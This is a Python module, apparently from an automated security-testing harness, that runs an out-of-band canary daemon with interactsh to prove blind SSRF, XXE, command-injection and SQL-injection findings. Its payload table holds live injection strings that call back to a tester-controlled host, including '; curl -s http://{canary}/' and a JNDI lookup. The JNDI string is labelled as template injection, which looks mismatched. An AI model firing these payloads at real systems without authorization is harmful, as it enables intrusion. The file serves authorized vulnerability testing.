"""TASK-18 — out-of-band (OAST) canary daemon: proof of execution for blind injections.

Why this exists
---------------
Half of the interesting injection classes on a modern web/API target are *blind*: the
response says nothing, and the only evidence that the payload executed is that the target
later resolved or fetched something we control (SSRF fetch, XXE external entity, SSTI
command execution, blind command injection, DNS-based SQLi, header/log injection). Without
an OOB channel the orchestrator can only report a hypothesis, and a hypothesis cannot win a
bounty.

Design
------
* The interaction platform is the project-provided ``interactsh-client`` binary (installed and
  checksum-verified by onboarding). We deliberately drive the binary instead of re-implementing
  the interactsh REST handshake: sessions are ECDH + AES-GCM encrypted per client, the wire
  format has shifted across releases, and the binary is version-agnostic. The daemon spawns
  ``interactsh-client -silent -json -o <jsonl>`` and tails that JSONL.
* Servers are tried in order: ``REDLOOM_OAST_SERVER[S]`` (self-hosted first) then the public
  ``oast.fun`` / ``oast.pro`` fallbacks, so an offline self-hosted box degrades gracefully
  instead of killing the layer.
* Every canary is a DNS label that encodes *who it belongs to and why it was sent*:
  ``<mission-tag>-h<hypothesis>-<payload-type>-<nonce>.<domain>``. Correlation therefore needs
  no cross-process registry, and callbacks belonging to another mission (or a scanner on the
  same public domain) are recognised as foreign and dropped — public OAST domains are shared,
  so an untagged match would manufacture false positives.
* The mission DB is authoritative (``oast_sessions`` + ``oob_callback_events``); the JSONL and a
  small session file under ``<mission-dir>/artifacts/oast/`` are the transport. An event that
  correlates to an *active* canary is emitted as a candidate finding with the raw interaction
  attached, so the deterministic verifier — not the model — promotes it to TIER_A.

Modes
-----
``canary``   mint (and optionally emit) one canary + ready-to-inject payload per request
``daemon``   hold a session open, tail interactions, persist correlated events (budget-bounded)
``poll``     one-shot: correlate whatever the live session has recorded so far, then exit
``events``   print correlated callbacks already persisted (evidence retrieval / re-verify)
``stop``     terminate the client for a server and mark the session stopped

Raw interaction lines are never trusted as findings on their own: they are stored verbatim so
the verifier can re-check the canary match against the active canary set.
"""

from __future__ import annotations

import argparse
import json
import os
import re
import secrets
import signal
import sqlite3
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from harness.core.memory import MissionStore  # noqa: E402

USER_AGENT = "redloom-oast/1.0 (+https://localhost; authorized security testing)"

#: Public fallbacks, tried only after any self-hosted server from configuration/env.
PUBLIC_FALLBACK_SERVERS = ("https://oast.fun", "https://oast.pro")

#: Payload shapes the harness injects, with the CWE the OOB hit actually proves.
PAYLOAD_TEMPLATES: dict[str, dict[str, str]] = {
    "blind_ssrf": {"cwe": "CWE-918", "template": "http://{canary}/", "inject": "value"},
    "xxe": {
        "cwe": "CWE-611",
        "template": '<!DOCTYPE r [<!ENTITY x SYSTEM "http://{canary}/">]><r>&x;</r>',
        "inject": "body",
    },
    "ssti": {"cwe": "CWE-1336", "template": "${jndi:ldap://{canary}/a}", "inject": "value"},
    "cmdi": {"cwe": "CWE-78", "template": "; curl -s http://{canary}/", "inject": "value"},
    "sqli_dns": {"cwe": "CWE-89", "template": "'+(SELECT load_file(concat('\\\\\\\\', '{canary}', '\\\\foo')))+'", "inject": "value"},
    "header": {"cwe": "CWE-113", "template": "{canary}", "inject": "header"},
}

LABEL_TOKEN_RE = re.compile(r"[a-z0-9][a-z0-9\-]{2,80}")
#: Underscores are deliberately allowed inside labels. Canary labels embed the payload class
#: (``blind_ssrf``, ``sqli_dns``), and a host regex restricted to ``[a-z0-9-]`` would silently
#: chop such a host at the underscore — the extracted first label would then be the *nonce*,
#: so those two payload classes could never correlate and would report 0 findings forever.
HOST_RE = re.compile(
    r"\b([a-z0-9_][a-z0-9_\-]{0,62}(?:\.[a-z0-9_][a-z0-9_\-]{0,62})+)\b", re.IGNORECASE
)
CANARY_SHAPE_RE = re.compile(r"^(?P<tag>[a-z0-9]{4,24})-h(?P<hypothesis>\d{1,9})-(?P<payload>[a-z0-9_]{1,24})-(?P<nonce>[a-z0-9]{6,16})$")
BARE_LABEL_RE = re.compile(r"^[a-z0-9_][a-z0-9_\-]{0,62}$", re.IGNORECASE)

# Where an interaction record hides the hostname we are looking for. interactsh has renamed these
# fields across releases: older builds emit `qname`/`url`, while 1.4.1 writes only `raw-request`
# (the literal request line, with the canary inside the `Host:` header / QUESTION SECTION) plus a
# dot-less `full-id`. Reading one field name only is a silent failure: the record parses fine, the
# canary really did fire, and the mission still reports zero findings, so the correlator reads
# every shape it has ever seen.
HOST_KEYS = (
    "qname", "host", "url", "path", "full-id", "full_id", "full-text", "fulltext", "raw",
    "raw-request", "raw_request", "raw-response", "raw_response", "payload", "uri", "matcher-name",
    "extra", "metadata",
)
LABEL_KEYS = ("full-id", "full_id", "unique-id", "unique_id", "qname", "host")

# Flags accepted by the pinned interactsh-client 1.4.1 (verified against `-h`). There is no
# `-silent` in this release: passing one makes the client print "flag provided but not defined" and
# exit before registering, which used to look like a quiet server with no callbacks. `-duc` keeps
# the client from phoning home for an update check inside a probe window, and `-ps/-psf` is the
# only machine-readable channel for the interaction domain the platform assigned us.
CLIENT_FLAGS = (
    "-json", "-o", "-server", "-token", "-duc", "-ps", "-psf", "-pi", "-n", "-nf", "-t", "-s",
)


class OastError(Exception):
    def __init__(self, kind: str, message: str) -> None:
        super().__init__(message)
        self.kind = kind
        self.message = message


def _emit(payload: dict[str, Any], exit_code: int = 0) -> None:
    print(json.dumps(payload, ensure_ascii=False, default=str))
    raise SystemExit(exit_code)


def _mission_dir(raw: str | None) -> Path:
    if not raw:
        raise OastError("INTEGRATION_UNAVAILABLE", "--mission-dir is required so callbacks can be attributed")
    path = Path(raw).resolve()
    if not path.is_dir():
        raise OastError("INTEGRATION_UNAVAILABLE", f"--mission-dir does not exist: {path}")
    return path


def _artifacts_dir(mission_dir: Path) -> Path:
    out = mission_dir / "artifacts" / "oast"
    out.mkdir(parents=True, exist_ok=True)
    return out


def _server_urls() -> list[str]:
    raw = os.environ.get("REDLOOM_OAST_SERVERS", "").strip()
    servers = [s.strip().rstrip("/") for s in raw.split(",") if s.strip()]
    single = os.environ.get("REDLOOM_OAST_SERVER", "").strip().rstrip("/")
    if single:
        servers.insert(0, single)
    for server in PUBLIC_FALLBACK_SERVERS:
        if server not in servers:
            servers.append(server)
    return servers


def _client_cmdline(pid: int) -> str:
    try:
        raw = Path(f"/proc/{int(pid)}/cmdline").read_bytes()
    except (OSError, ValueError):
        return ""
    return raw.replace(b"\0", b" ").decode("utf-8", "replace").strip()


def _looks_like_client(pid: int) -> bool:
    return "interactsh-client" in _client_cmdline(pid)


def _terminate_client(pid: int) -> bool:
    """SIGTERM the recorded interactsh client, and nothing else.

    The pid comes from a session file that outlives the process it describes, so after a harness
    restart the number may already belong to an unrelated process. Killing the process group of such
    a recycled pid would take down an innocent workload (possibly another mission's tool, or even
    the harness), so the signal is only sent when /proc confirms the pid really is our client.
    A survivor is left running and the caller marks its session stopped, but the return value says
    which of the two happened: the caller must not claim a closed listener that is still holding the
    platform's payload.
    """
    if not _pid_alive(pid) or not _looks_like_client(pid):
        return False
    try:
        os.killpg(os.getpgid(pid), signal.SIGTERM)
    except OSError:
        try:
            os.kill(pid, signal.SIGTERM)
        except OSError:
            return False
    # A signal is a request, not an outcome — a client wedged in a socket read can survive SIGTERM,
    # and a session reported "stopped" over a living listener is a silent leak of a payload slot.
    # Confirm the exit inside a short window.  An empty cmdline counts as gone: a child we spawned
    # ourselves is a zombie until this process exits, and it is already dead at that point.
    deadline = time.monotonic() + 2.0
    while time.monotonic() < deadline:
        if not _pid_alive(pid) or not _client_cmdline(pid):
            return True
        time.sleep(0.05)
    return False


def _client_binary(tools_root: str | None) -> str:
    candidates = []
    if tools_root:
        candidates.append(Path(tools_root).expanduser() / "bin" / "interactsh-client")
    candidates.append(Path.home() / ".tools" / "bin" / "interactsh-client")
    for candidate in candidates:
        if candidate.is_file() and os.access(candidate, os.X_OK):
            return str(candidate)
    from shutil import which

    found = which("interactsh-client")
    if found:
        return found
    raise OastError("TOOL_UNAVAILABLE", "interactsh-client not found (run `harness onboard`)")


def mission_tag(mission_id: str) -> str:
    """Short, DNS-safe owner label. Foreign-mission callbacks are rejected on this prefix.

    Padded to the minimum label length the correlation regex accepts, so an unusually short
    mission id can never mint canaries that its own matcher would reject.
    """
    slug = re.sub(r"[^a-z0-9]", "", (mission_id or "").lower())[:14]
    return ("m" + slug).ljust(4, "0")


def new_canary(
    mission_id: str,
    hypothesis_id: int | None,
    endpoint_id: str,
    param: str,
    payload_type: str,
    *,
    domain: str = "",
    nonce: str | None = None,
) -> dict[str, str]:
    """Mint a unique, self-describing canary label for one (hypothesis, endpoint, param, payload).

    ``endpoint_id`` and ``param`` are kept out of the DNS label (they can be long, uppercase or
    punctuation-laden, and labels are 63 bytes) but are stored with the canary, so correlation
    still recovers which endpoint and parameter fired.
    """
    shape = PAYLOAD_TEMPLATES.get(payload_type)
    if shape is None:
        raise OastError("BAD_REQUEST", f"unknown payload_type '{payload_type}' (known: {', '.join(sorted(PAYLOAD_TEMPLATES))})")
    label = (
        f"{mission_tag(mission_id)}-h{int(hypothesis_id or 0)}-{payload_type}-"
        f"{(nonce or secrets.token_hex(5))}"
    )
    canary = f"{label}.{domain}" if domain else label
    return {
        "canary": canary,
        "label": label,
        "hypothesis_id": str(int(hypothesis_id or 0)),
        "endpoint_id": endpoint_id or "",
        "param": param or "",
        "payload_type": payload_type,
        "cwe": shape["cwe"],
        "payload": shape["template"].replace("{canary}", canary),
        "inject": shape["inject"],
    }


def canary_lookup_key(canary: str) -> str:
    """Stable key for an issued canary: the label minus any platform domain suffix."""
    label = (canary or "").strip().lower().rstrip(".")
    return label.split(".", 1)[0]


def candidate_hosts(record: dict[str, Any]) -> list[str]:
    """Every host-looking string in one interaction record, in the order we should trust them."""
    out: list[str] = []

    def add(value: Any) -> None:
        if isinstance(value, str):
            for match in HOST_RE.findall(value):
                low = match.lower().strip(".")
                if low and low not in out:
                    out.append(low)
        elif isinstance(value, dict):
            for item in value.values():
                add(item)
        elif isinstance(value, list):
            for item in value:
                add(item)

    for key in HOST_KEYS:
        add(record.get(key))
    # interactsh 1.4.x also reports the id as a *bare* label (`full-id` without the zone), which
    # HOST_RE cannot see because it demands a dot. Without this pass a canary that fired over DNS
    # is invisible on builds that omit the qname field.
    for key in LABEL_KEYS:
        value = record.get(key)
        if not isinstance(value, str):
            continue
        low = value.strip().strip(".").lower()
        if "." not in low and BARE_LABEL_RE.match(low) and low not in out:
            out.append(low)
    return out


def match_canary(record: dict[str, Any], *, own_tag: str, active: dict[str, dict[str, Any]]) -> dict[str, Any] | None:
    """Resolve one interaction to an active canary of *this* mission, else None (foreign).

    Public OAST domains are shared by every scanner on the internet, so a bare hit is worthless.
    A match requires the mission tag in the first label AND an issued, still-active canary with
    that exact label — anything else is noise from another tenant and must not become a finding.
    """
    for host in candidate_hosts(record):
        first = host.split(".", 1)[0]
        parsed = CANARY_SHAPE_RE.match(first)
        if not parsed:
            continue
        if parsed.group("tag") != own_tag:
            continue
        known = active.get(first)
        if known is None:
            continue
        return {
            "matched_label": first,
            "canary": known.get("canary", first),
            "hypothesis_id": int(known.get("hypothesis_id") or parsed.group("hypothesis") or 0) or None,
            "endpoint": known.get("endpoint_id", ""),
            "param": known.get("param", ""),
            "payload_type": known.get("payload_type", parsed.group("payload")),
            "matched_host": host,
        }
    return None


def classify_interaction(
    record: dict[str, Any],
    *,
    own_tag: str,
    active: dict[str, dict[str, Any]],
    consumed: set[str] | frozenset[str] = frozenset(),
) -> tuple[str, dict[str, Any] | None]:
    """Label one interaction for signal accounting: matched / duplicate / own_unknown / foreign.

    Only `matched` may become a finding. The other three all mean "nothing happened" but they mean
    very different things to the orchestrator, and collapsing them into one counter would push it to
    abandon a live canary that is simply still waiting:

    * `duplicate`    — a repeat callback for a canary already turned into a finding (or already
      correlated in an earlier invocation; the store dedupes, but the feed must say why).
    * `own_unknown`  — carries this mission's tag but no issued canary (expired, or minted by a
      previous process whose canaries.json was replaced).
    * `foreign`      — another tenant on the shared public OAST domain; not ours at all.
    """
    seen_own_tag = False
    for host in candidate_hosts(record):
        first = host.split(".", 1)[0]
        parsed = CANARY_SHAPE_RE.match(first)
        if not parsed:
            continue
        if parsed.group("tag") != own_tag:
            continue
        seen_own_tag = True
        if first in active:
            return "matched", match_canary(record, own_tag=own_tag, active=active)
        if first in consumed:
            return "duplicate", None
    return ("own_unknown" if seen_own_tag else "foreign"), None


def _recorded_labels(store: MissionStore, mission_id: str) -> set[str]:
    """Labels already correlated into `oob_callback_events` for this mission."""
    try:
        return {str(row.get("matched_label") or "") for row in store.list_oob_events(mission_id, limit=500)} - {""}
    except sqlite3.Error:
        return set()


def _read_registration(jsonl: Path, *, wait_s: float) -> dict[str, Any]:
    """Wait for the client's own session record so we learn the assigned interaction domain."""
    deadline = time.monotonic() + max(1.0, wait_s)
    while time.monotonic() < deadline:
        if jsonl.exists():
            for line in jsonl.read_text(encoding="utf-8", errors="replace").splitlines():
                line = line.strip()
                if not line:
                    continue
                try:
                    record = json.loads(line)
                except json.JSONDecodeError:
                    continue
                protocol = str(record.get("protocol") or "").lower()
                if protocol in ("registration", "session", "registered"):
                    return record
        time.sleep(0.25)
    return {}


def _domain_from(record: dict[str, Any]) -> str:
    """Payload host (``<33-char-id>.oast.fun``) announced by a registration record, verbatim.

    Measured against the live platform: the payload store hands out ``<correlation-id>.<zone>`` and
    the server correlates *any* host containing that payload id as a label or label prefix
    (``probe.<id>.<zone>``, ``x.y.<id>.<zone>`` and ``<prefix>-<id>.<zone>`` all fired, while a
    label under the bare zone ``<label>.<zone>`` produced an HTTP 200 from the catch-all resolver and
    zero delivered interactions).  So the payload host, not the zone, is what a canary must be
    prefixed with.  Three labels minimum, so a stray ``Server: oast.fun`` is never mistaken for one.
    """
    for host in candidate_hosts(record):
        if len(host.split(".")) >= 3:
            return host
    return ""


def _domain_from_text(text: str) -> str:
    """Payload host from any text that mentions it (payload store file, or client banner)."""
    for host in HOST_RE.findall(text or ""):
        host = host.lower().strip(".")
        if len(host.split(".")) >= 3:
            return host
    return ""


def _payload_file(artifacts: Path, server: str) -> Path:
    slug = re.sub(r"[^a-z0-9]", "", server.lower())[:40] or "srv"
    return artifacts / f"payloads-{slug}.txt"


def _learn_domain(jsonl: Path, payloads: Path, log: Path, *, wait_s: float) -> str:
    """Learn the interaction zone by every channel this client build offers.

    ``-psf`` (payload store) is the supported machine-readable channel; the registration record in
    the interaction file covers older builds; the banner line in the client log covers builds that
    write neither. Each channel is checked every tick because the client may take seconds to
    register, and giving up early silently produced payloads with no zone in them — a canary that
    can never fire, reported as a successful canary issue.
    """
    deadline = time.monotonic() + max(1.0, wait_s)
    while time.monotonic() < deadline:
        try:
            if payloads.is_file():
                domain = _domain_from_text(payloads.read_text(encoding="utf-8", errors="replace"))
                if domain:
                    return domain
        except OSError:
            pass
        registration = _read_registration(jsonl, wait_s=0.0)
        domain = _domain_from(registration) if registration else ""
        if domain:
            return domain
        try:
            domain = _domain_from_text(log.read_text(encoding="utf-8", errors="replace"))
        except OSError:
            domain = ""
        if domain:
            return domain
        time.sleep(0.25)
    return ""


def _spawn_client(
    binary: str, server: str, jsonl: Path, log: Path, *, payloads: Path | None = None
) -> subprocess.Popen[bytes]:
    cmd = [binary, "-json", "-o", str(jsonl), "-server", server, "-duc"]
    if payloads is not None:
        cmd += ["-ps", "-psf", str(payloads)]
    token = os.environ.get("REDLOOM_OAST_TOKEN", "").strip()
    if token:
        cmd += ["-token", token]
    unknown = [flag for flag in cmd[1:] if flag.startswith("-") and flag not in CLIENT_FLAGS]
    if unknown:
        raise OastError("TOOL_UNAVAILABLE", f"interactsh-client flag not in the pinned flag set: {unknown[0]}")
    out = open(log, "ab")  # noqa: SIM173 - client needs an inheritable fd, not a pipe
    try:
        return subprocess.Popen(  # noqa: S603
            cmd,
            stdout=out,
            stderr=subprocess.STDOUT,
            stdin=subprocess.DEVNULL,
            start_new_session=True,
        )
    finally:
        out.close()


def _session_file(artifacts: Path, server: str) -> Path:
    slug = re.sub(r"[^a-z0-9]", "", server.lower())[:40] or "server"
    return artifacts / f"session-{slug}.json"


def _load_session(artifacts: Path, server: str) -> dict[str, Any]:
    path = _session_file(artifacts, server)
    if not path.is_file():
        return {}
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except json.JSONDecodeError:
        return {}
    return data if isinstance(data, dict) else {}


def _save_session(artifacts: Path, server: str, payload: dict[str, Any]) -> None:
    _session_file(artifacts, server).write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")


def _pid_alive(pid: int) -> bool:
    if pid <= 0:
        return False
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    except PermissionError:
        return True
    return True


def _iter_new_records(jsonl: Path, offset: int) -> tuple[list[dict[str, Any]], int]:
    """Read only the bytes appended since ``offset``; a torn trailing line stays unread."""
    if not jsonl.exists():
        return [], offset
    size = jsonl.stat().st_size
    if size < offset:  # rotated/truncated by the client: re-read from the start
        offset = 0
    with jsonl.open("r", encoding="utf-8", errors="replace") as handle:
        handle.seek(offset)
        chunk = handle.read()
        new_offset = handle.tell()
    records: list[dict[str, Any]] = []
    lines = chunk.splitlines()
    if chunk and not chunk.endswith("\n"):
        new_offset -= len(lines[-1].encode("utf-8", errors="replace"))
        lines = lines[:-1]
    for line in lines:
        line = line.strip()
        if not line:
            continue
        try:
            record = json.loads(line)
        except json.JSONDecodeError:
            continue
        if isinstance(record, dict):
            records.append(record)
    return records, new_offset


def _active_canaries(store: MissionStore, mission_id: str) -> dict[str, dict[str, Any]]:
    """Issued canaries for this mission, keyed by label. Stored as one JSON artifact per mission."""
    path = _artifacts_dir(store.mission_dir) / "canaries.json"
    if not path.is_file():
        return {}
    try:
        data = json.loads(path.read_text(encoding="utf-8"))
    except json.JSONDecodeError:
        return {}
    out: dict[str, dict[str, Any]] = {}
    for item in data.get("canaries", []) if isinstance(data, dict) else []:
        if not isinstance(item, dict):
            continue
        key = canary_lookup_key(str(item.get("canary") or ""))
        if key and not item.get("consumed"):
            out[key] = item
    return out


def _register_canaries(store: MissionStore, mission_id: str, minted: list[dict[str, str]]) -> int:
    path = _artifacts_dir(store.mission_dir) / "canaries.json"
    try:
        data = json.loads(path.read_text(encoding="utf-8")) if path.is_file() else {}
    except json.JSONDecodeError:
        data = {}
    existing = {canary_lookup_key(str(i.get("canary") or "")) for i in (data.get("canaries") if isinstance(data, dict) else []) or [] if isinstance(i, dict)}
    records = list(data.get("canaries") or []) if isinstance(data, dict) else []
    added = 0
    for item in minted:
        key = canary_lookup_key(item["canary"])
        if key in existing:
            continue
        records.append({**item, "issued_at": time.strftime("%Y-%m-%dT%H:%M:%S%z")})
        existing.add(key)
        added += 1
    payload = {"mission_id": mission_id, "tag": mission_tag(mission_id), "canaries": records[-2000:]}
    path.write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    return added


def _consume_canaries(store: MissionStore, mission_id: str, labels: set[str]) -> int:
    """Mark minted canaries as spent, so a later invocation never re-matches the same callback.

    Correlation is already unique in `oob_callback_events`; this keeps `active_canaries` truthful in
    the feed and stops the planner from burning steps polling a canary that has already paid out.
    """
    if not labels:
        return 0
    path = _artifacts_dir(store.mission_dir) / "canaries.json"
    try:
        data = json.loads(path.read_text(encoding="utf-8")) if path.is_file() else {}
    except json.JSONDecodeError:
        return 0
    records = data.get("canaries") if isinstance(data, dict) else None
    if not isinstance(records, list):
        return 0
    changed = 0
    for item in records:
        if not isinstance(item, dict) or item.get("consumed"):
            continue
        if canary_lookup_key(str(item.get("canary") or "")) in labels:
            item["consumed"] = True
            item["consumed_at"] = time.strftime("%Y-%m-%dT%H:%M:%S%z")
            changed += 1
    if changed:
        payload = {"mission_id": mission_id, "tag": mission_tag(mission_id), "canaries": records[-2000:]}
        path.write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n", encoding="utf-8")
    return changed


def _findings_for(events: list[dict[str, Any]]) -> list[dict[str, Any]]:
    out = []
    for row in events:
        payload_type = str(row.get("payload_type") or "")
        shape = PAYLOAD_TEMPLATES.get(payload_type, {})
        out.append(
            {
                "candidate_id": f"oob-{row.get('protocol', 'oob')}-{row.get('id', row.get('matched_label', ''))}",
                "verifier_type": "oob_callback_confirmed",
                "cve_cwe": shape.get("cwe", "CWE-NONE"),
                "cwe": shape.get("cwe", "CWE-NONE"),
                "payload_type": payload_type,
                "protocol": row.get("protocol"),
                "severity": "HIGH",
                "confidence": "high",
                "title": (
                    f"Out-of-band callback proves {payload_type or 'blind'} execution on "
                    f"{row.get('endpoint') or row.get('param') or 'an injected parameter'}"
                ),
                "evidence": {
                    "canary": row.get("canary"),
                    "protocol": row.get("protocol"),
                    "matched_host": row.get("matched_host") or row.get("matched_label"),
                    "raw_interaction": row.get("raw_json"),
                    "observed_at": row.get("observed_at"),
                },
                "replay": {"tool": "oast_daemon", "mode": "events", "canary": row.get("canary")},
            }
        )
    return out


def mode_canary(args: argparse.Namespace) -> None:
    mission_dir = _mission_dir(args.mission_dir)
    store = MissionStore(mission_dir)
    artifacts = _artifacts_dir(mission_dir)
    session = _load_session(artifacts, args.server or "") or {}
    domain = args.domain or str(session.get("domain") or "")
    listener_error = ""
    if not domain and not args.no_listener:
        # A canary without an interaction zone is a hostname nothing can resolve. Handing one to the
        # planner reported "blind test issued" for a test that could never fire, so the listener is
        # bootstrapped (or reused) here, bounded by --handshake-s, and the failure is reported when
        # it cannot be — a label-only payload is still minted, it is simply marked incomplete.
        # This leg runs inside a planner step budget, so it must not inherit a handshake wait long
        # enough to eat the step: 3 s floor (a healthy platform hands out a payload in well under a
        # second), 25 s ceiling.  The daemon leg keeps whatever budget it was given.
        probe_args = argparse.Namespace(**vars(args))
        probe_args.handshake_s = min(max(3.0, float(args.handshake_s)), 25.0)
        try:
            server, session = _open_session(probe_args, _client_binary(args.tools_root), artifacts)
            domain = str(session.get("domain") or "")
            store.upsert_oast_session(
                args.mission_id,
                server=server,
                domain=domain,
                tag=mission_tag(args.mission_id),
                client_pid=int(session.get("pid") or 0),
                status="active",
            )
        except OastError as exc:
            listener_error = f"{exc.kind}: {exc.message}"
    try:
        minted = [
            new_canary(
                args.mission_id,
                args.hypothesis_id,
                args.endpoint or args.target,
                args.param,
                payload_type,
                domain=domain,
            )
            for payload_type in (args.payload_type or ["blind_ssrf"])
        ]
    except OastError as exc:
        _emit({"tool": "oast_daemon", "mode": "canary", "error_kind": exc.kind, "error": exc.message,
               "candidate_findings": [], "signals": {}}, 2)
    added = _register_canaries(store, args.mission_id, minted)
    # "Live" is a claim about a process, not about a string: a domain read from a stale session file
    # means nothing unless the client behind it is still running, and the planner keeps issuing blind
    # tests for a dead listener otherwise.
    listener_live = bool(domain) and _pid_alive(int(session.get("pid") or 0))
    if domain and not listener_live:
        listener_error = listener_error or (
            f"listener for {domain} is not running any more (pid {int(session.get('pid') or 0)} is gone)")
    _emit({
        "tool": "oast_daemon",
        "mode": "canary",
        "candidate_findings": [],
        "signals": {
            "canaries_issued": added,
            "domain_known": bool(domain),
            "listener_live": listener_live,
            "listener_error": listener_error,
            "payload_incomplete": bool(not domain),
            "mission_tag": mission_tag(args.mission_id),
            "canary": minted[0]["canary"] if minted else "",
            "payload": minted[0]["payload"] if minted else "",
            "payload_type": minted[0]["payload_type"] if minted else "",
            "inject": minted[0]["inject"] if minted else "",
            "cwe": minted[0]["cwe"] if minted else "",
        },
        "canaries": minted,
    })


def mode_stop(args: argparse.Namespace) -> None:
    store = MissionStore(_mission_dir(args.mission_dir))
    artifacts = _artifacts_dir(store.mission_dir)
    servers = [args.server] if args.server else _server_urls()
    stopped = 0
    closed = 0
    for server in servers:
        session = _load_session(artifacts, server)
        if not session:
            continue
        if _terminate_client(int(session.get("pid") or 0)):
            stopped += 1
        closed += 1
        session["status"] = "stopped"
        _save_session(artifacts, server, session)
        store.upsert_oast_session(args.mission_id, server=server, domain=str(session.get("domain") or ""),
                                  tag=str(session.get("tag") or ""), status="stopped")
    _emit({"tool": "oast_daemon", "mode": "stop", "candidate_findings": [],
           "signals": {"sessions_stopped": closed, "clients_terminated": stopped,
                       "clients_survived": closed - stopped,
                       "events_recorded": store.count_oob_events(args.mission_id)}})


def mode_events(args: argparse.Namespace) -> None:
    store = MissionStore(_mission_dir(args.mission_dir))
    rows = store.list_oob_events(args.mission_id, hypothesis_id=args.hypothesis_id, canary=args.canary, limit=args.limit)
    for row in rows:
        try:
            row["raw_json"] = json.loads(row.get("raw_json") or "{}")
        except json.JSONDecodeError:
            row["raw_json"] = {}
    _emit({
        "tool": "oast_daemon",
        "mode": "events",
        "candidate_findings": _findings_for(rows),
        "signals": {"oob_events": len(rows), "hypotheses_with_callbacks": len({r.get("hypothesis_id") for r in rows if r.get("hypothesis_id")})},
        "events": rows[:50],
    })


def _open_session(args: argparse.Namespace, binary: str, artifacts: Path) -> tuple[str, dict[str, Any]]:
    """Start a client on the first server that hands us an interaction domain."""
    errors: list[str] = []
    for server in _server_urls():
        session = _load_session(artifacts, server)
        pid = int(session.get("pid") or 0)
        # Reuse only a session that is *ours and provably alive*: an empty domain means the client
        # never registered, a `stopped` status means a leg already closed it, and a recycled pid can
        # belong to any process at all.  Attaching to such a session yields a listener that receives
        # nothing while every leg reports it as live.
        if (session.get("domain") and str(session.get("status") or "") == "active"
                and _pid_alive(pid) and _looks_like_client(pid)):
            return server, session
        jsonl = artifacts / f"interactions-{re.sub(r'[^a-z0-9]', '', server.lower())[:40] or 'srv'}.jsonl"
        log = artifacts / f"client-{re.sub(r'[^a-z0-9]', '', server.lower())[:40] or 'srv'}.log"
        payloads = _payload_file(artifacts, server)
        if _looks_like_client(pid):
            _terminate_client(pid)
        jsonl.touch(exist_ok=True)
        try:
            proc = _spawn_client(binary, server, jsonl, log, payloads=payloads)
        except OSError as exc:
            errors.append(f"{server}: spawn failed ({exc})")
            continue
        domain = _learn_domain(jsonl, payloads, log, wait_s=args.handshake_s)
        payload = {
            "server": server,
            "pid": proc.pid,
            "jsonl": str(jsonl),
            "domain": domain,
            "tag": mission_tag(args.mission_id),
            "status": "active",
            "started_at": int(time.time()),
        }
        _save_session(artifacts, server, payload)
        if not domain:
            errors.append(f"{server}: no registration record within {args.handshake_s}s")
            continue
        return server, payload
    raise OastError("INTEGRATION_UNAVAILABLE", "no OAST server handed out a session (" + "; ".join(errors) + ")")


def mode_daemon(args: argparse.Namespace) -> None:
    mission_dir = _mission_dir(args.mission_dir)
    store = MissionStore(mission_dir)
    artifacts = _artifacts_dir(mission_dir)
    binary = _client_binary(args.tools_root)
    server, session = _open_session(args, binary, artifacts)
    store.upsert_oast_session(
        args.mission_id, server=server, domain=str(session.get("domain") or ""),
        tag=mission_tag(args.mission_id), client_pid=int(session.get("pid") or 0), status="active",
    )
    jsonl = Path(str(session.get("jsonl") or (artifacts / "interactions.jsonl")))
    # Resume from the last consumed byte and persist the offset on exit, so a callback that landed
    # *before* this invocation (an SSRF fetch is usually faster than the next orchestrator step) is
    # still correlated exactly once, while a later poll cannot re-report the same interaction.
    offset = int(session.get("offset") or 0)
    if not jsonl.exists():
        offset = 0
    elif jsonl.stat().st_size < offset:
        offset = 0
    events: list[dict[str, Any]] = []
    foreign = 0
    unmatched = 0
    duplicate = 0
    deadline = time.monotonic() + max(5.0, args.budget_s)
    own_tag = mission_tag(args.mission_id)
    # Evidence, not intent, decides what is still outstanding: the file cursor may only advance past
    # records this process actually finished handling.  A batch interrupted by a database error is
    # therefore re-read by the next leg, where the rows already inserted are absorbed by the
    # uniqueness constraint and the missing ones are finally correlated.
    safe_offset = offset
    # Seeds the duplicate class across process boundaries: a callback correlated by an earlier
    # invocation is not "an unmatched canary still waiting", it is evidence we already have.
    consumed = _recorded_labels(store, args.mission_id)
    active = {k: v for k, v in _active_canaries(store, args.mission_id).items() if k not in consumed}
    newly_consumed: set[str] = set()
    try:
        while time.monotonic() < deadline:
            records, offset = _iter_new_records(jsonl, offset)
            if records:
                # Canaries are minted by other legs while this listener is running, and a canary
                # issued after this process started was not in the opening snapshot: without the
                # refresh a callback that arrived for it is filed as "our own unknown traffic" and
                # lost.  Already-recorded labels stay excluded so a re-read batch cannot re-report.
                fresh = _active_canaries(store, args.mission_id)
                active = {k: v for k, v in fresh.items() if k not in consumed} | active
            for record in records:
                protocol = str(record.get("protocol") or "").lower()
                if protocol in ("registration", "session", "registered"):
                    continue
                kind, hit = classify_interaction(record, own_tag=own_tag, active=active, consumed=consumed)
                if hit is None:
                    if kind == "duplicate":
                        duplicate += 1
                    elif kind == "own_unknown":
                        unmatched += 1
                    else:
                        foreign += 1
                    continue
                row_id = store.record_oob_event(
                    args.mission_id,
                    canary=hit["canary"],
                    hypothesis_id=hit["hypothesis_id"],
                    endpoint=hit["endpoint"],
                    param=hit["param"],
                    payload_type=hit["payload_type"],
                    protocol=protocol or "dns",
                    matched_label=hit["matched_label"],
                    raw=record,
                )
                if row_id is not None:
                    # `protocol` must travel with the row: _findings_for() copies it into the
                    # candidate, and the deterministic verifier rejects an OOB proof whose
                    # interaction protocol is unknown.
                    row = {"id": row_id, "protocol": protocol or "dns", **hit,
                           "raw_json": record, "observed_at": record.get("timestamp") or ""}
                    events.append(row)
                    # One finding per canary, not one per retry: drop it from the active set and
                    # persist `consumed` so neither this process nor a later one re-reports it.
                    label = str(hit["matched_label"])
                    active.pop(label, None)
                    consumed.add(label)
                    newly_consumed.add(label)
            safe_offset = offset
            if events and not args.stay:
                break
            time.sleep(args.poll_interval_s)
    finally:
        session["offset"] = safe_offset
        _save_session(artifacts, server, session)
        _consume_canaries(store, args.mission_id, newly_consumed)
        if not args.stay and args.stop_when_done:
            # The client is only ours while /proc agrees; close the session either way so a finished
